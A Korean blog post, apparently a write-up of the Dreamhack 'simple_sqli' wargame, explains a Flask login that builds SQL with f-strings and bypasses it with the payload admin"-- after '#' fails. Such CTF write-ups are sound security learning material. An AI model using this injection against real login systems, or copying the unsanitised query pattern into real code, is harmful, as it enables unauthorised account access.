---
title: "Dreamhack simple_sqli"
category: "ctf-wargame"
date: "2025-11-20"
summary: "로그인 질의에 큰따옴표와 -- 주석을 넣어 admin 비밀번호 검사를 건너뛰었다. #은 안 됐다."
tags: ["Wargame","Dreamhack","웹 보안","SQL Injection"]
status: "published"
---

로그인 하나만 있는 Flask 앱이다. 소스를 보면 DB에 guest/guest와 admin 계정이 들어가는데, admin 비밀번호는 실행할 때마다 랜덤으로 만들어진다.

```py
db.execute(f'insert into users(userid, userpassword) values ("guest", "guest"), ("admin", "{binascii.hexlify(os.urandom(16)).decode("utf8")}");')
```

guest로 로그인해 보면 인사 알림창만 뜨고 끝난다. admin으로 로그인해야 플래그가 나온다.

```py
res = query_db(f'select * from users where userid="{userid}" and userpassword="{userpassword}"')
if res:
    userid = res[0]
    if userid == 'admin':
        return f'hello {userid} flag is {FLAG}'
```

입력값이 질의 문자열에 그대로 들어간다. admin 비밀번호를 모르니 비밀번호 조건을 주석으로 잘라 내면 된다.

## 시도

`admin#`처럼 넣으면 `#`이 문자열 안에 들어가서 그냥 글자로 취급된다. 그래서 큰따옴표로 문자열을 먼저 닫고 `#`으로 주석을 걸어 봤는데, 서버 에러가 나면서 로그인에 실패했다.

다른 주석 방식인 `--`로 바꿔 넣었다.

```txt
userid: admin"--
userpassword: (아무 값)
```

질의는 이렇게 된다.

```sql
select * from users where userid="admin"-- " and userpassword="..."
```

비밀번호 조건이 주석이 되면서 admin으로 로그인됐고 플래그가 나왔다.
